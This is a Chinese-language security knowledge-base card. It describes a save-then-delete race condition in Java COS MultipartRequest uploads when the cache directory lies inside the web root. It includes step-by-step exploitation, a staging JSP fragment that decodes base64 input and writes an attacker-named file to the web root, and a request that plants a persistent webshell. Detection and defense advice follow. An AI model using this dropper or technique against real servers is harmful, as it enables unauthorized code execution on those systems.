---
id: web-generic-file-upload-cos-multipartrequest-cache-dir-save-then-delete-race
title: Java COS MultipartRequest 上传组件缓存目录落在 Web 目录：先落盘后校验删除的时间竞争，同请求追加超大第二个文件延长窗口抢访问中转 JSP
type: scenario
domain: web
path: web/generic/file-upload
technique: cos-multipartrequest-cache-dir-save-then-delete-race
tags:
- web
- file-upload
- race-condition
- toctou
- java
- cos
- multipartrequest
- webshell
- jsp
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1537
  verified_at: '2026-12-22T15:46:24+08:00'
  notes: 已对照原文核对：cos.jar MultipartRequest 五参构造、反编译显示 FilePart 解析阶段即 writeTo(dir) 先落盘、saveDirectory 位于 Web 目录即任意文件上传、扩展名校验失败 s.delete() 删除仍留时间窗口、同一请求先传小中转 JSP 再追加超大第二文件拖长窗口、中转 JSP 的 FileOutputStream + sun.misc.BASE64Decoder 片段与访问 xxx.jsp?f=mm.jsp&c=aGVsbG8= 均与原文一致。原文示例程序名与类名未写入卡片，正文无云厂商名称。原文未给受影响版本，未设 affected_versions。与 web-generic-file-upload-save-then-validate-race 的 append 边界成立：本卡为 Java COS 组件 + 同请求超大文件延长窗口 + 中转 JSP，既有卡为 PHP move_uploaded_file→unlink 并发上传/访问。
url: /docs/web/generic/file-upload/web-generic-file-upload-cos-multipartrequest-cache-dir-save-then-delete-race/
draft: false
kb_aliases:
- COS MultipartRequest 时间竞争
- cos.jar 缓存目录 任意文件上传
- MultipartRequest saveDirectory 竞态
- 先落盘后删除 上传竞态 Java
- 超大文件 延长窗口 上传竞态
---

## 一句话结论

Java Web 用 COS 的 `MultipartRequest(request, saveDirectory, maxPostSize, encoding, renamePolicy)` 解析上传时，组件在业务校验之前就把文件写入 `saveDirectory`；如果开发者把缓存目录设在 Web 目录下，即便业务在扩展名校验失败后 `delete()` 删除文件，也存在「已落盘 → 校验删除」的时间窗口：攻击者在同一 multipart 请求里先上传一个小中转 JSP、再追加一个超大文件拖长解析时间，趁窗口访问中转 JSP，用它写出持久 WebShell。

## 原理

- **组件先落盘**：原文反编译 `MultipartRequest` 构造函数——`MultipartParser` 解析 HTTP 流，遇到 FilePart 就 `var17.writeTo(dir)` 写入 `saveDirectory` 并 `files.put(...)` 记录；全部 part 解析完构造函数才返回，业务校验在此之后。
- **缓存目录可控是前提**：`saveDirectory` 是构造参数之一。开发者把缓存目录设为 Web 目录（或 Web 目录下按日期建的子目录）时，上传的 `.jsp` 等文件直接落在可访问路径——本质是任意文件上传。
- **删除也挡不住**：业务校验扩展名失败后 `s.delete()` 删除文件，但删除发生在 `MultipartRequest` 构造完成（所有文件都解析完）之后；在此之前文件已经存在。
- **超大第二个文件延长窗口**：组件可连续读取多个文件（多个 multipart part）。同一请求先传小文件（中转 JSP），再传一个非常大的文件——解析/接收大文件耗时，把「第一个文件落盘 → 校验删除」的时间窗拉长，足够攻击者访问第一个文件。
- **中转 JSP 写持久马**：被访问时用 `FileOutputStream` + `sun.misc.BASE64Decoder` 把 `c` 参数解码写到 `f` 指定的 Web 路径，落地持久 shell（如 `mm.jsp`）。
- 原文另提到：第二个文件超大导致超出大小限制报错时，已落盘的文件也可能没人删除（"直接 getshell 了，虽然报错了，都没有人去删除那个"），非本文重点。

## 触发条件

- 应用使用 COS 的 `MultipartRequest`（cos.jar），`saveDirectory` 位于 Web 可访问目录（Web 根或其子目录）。
- 业务在 `MultipartRequest` 构造之后才做扩展名/类型校验，校验失败删除文件。
- 上传目录允许 JSP 解析（Tomcat 默认）。

## 利用步骤

1. 确认上传组件为 cos.jar `MultipartRequest`、缓存目录在 Web 目录：上传非法后缀看返回是否提示被删，但文件短暂存在。
2. 构造 multipart 请求：第一个文件为 `xxx.jsp` 中转文件，内容为原文片段（需补全 JSP 页头）：
   ```jsp
   java.io.FileOutputStream(application.getRealPath("/")+"/"+request.getParameter("f")).write(new sun.misc.BASE64Decoder().decodeBuffer(request.getParameter("c")));out.close();%>
   ```
3. 同一请求再追加一个超大文件（第二部分），拖长解析时间。
4. 发送请求的同时访问 `/upload/xxx.jsp?f=mm.jsp&c=aGVsbG8=`（`c` 为 base64 编码的 shell 内容），在中转文件被删前命中，即在 Web 根写出 `mm.jsp`。
5. 访问持久 shell。

## PoC

中转 JSP（原文片段）：

```jsp
java.io.FileOutputStream(application.getRealPath("/")+"/"+request.getParameter("f")).write(new sun.misc.BASE64Decoder().decodeBuffer(request.getParameter("c")));out.close();%>
```

访问：

```http
GET /upload/xxx.jsp?f=mm.jsp&c=aGVsbG8= HTTP/1.1
Host: target
```

（`c` 换成 base64 编码的持久 shell 内容；`aGVsbG8=` 只是原文示例的 hello。）

## 变体与关联

- 关联：[[web-generic-file-upload-save-then-validate-race]]（通用的先落盘后校验删除竞态，PHP 版本；本卡是 Java COS 组件 + 超大文件延长窗口）。
- 关联：[[web-generic-file-upload-weaver-ebridge-multipart-name-overwrite-jsp]]（同组件 O'Reilly MultipartRequest 同名 part 覆盖 files 哈希表）。
- 关联：[[web-generic-file-upload-libwan-pictureupload-name-concat-firstdot-jspx]]（同组件 MultipartRequest 先写临时目录再复制）。
- 变体：不做超大文件，改用并发上传 + 并发访问抢窗口（见 save-then-validate-race 卡）。
- 边界：缓存目录不在 Web 目录、校验通过前不落盘、或校验失败后把文件移出 Web 目录时无效。

## 检测与防御

- 检测：`MultipartRequest` 的 `saveDirectory` 指向 Web 目录；上传后紧跟对上传路径的访问；单请求含超大文件 + 可执行后缀文件。
- 防御：缓存目录设到 Web 目录之外（不可访问的临时目录），校验通过后再移动；先校验后落盘；上传目录禁止脚本解析；限制单请求文件大小与数量。
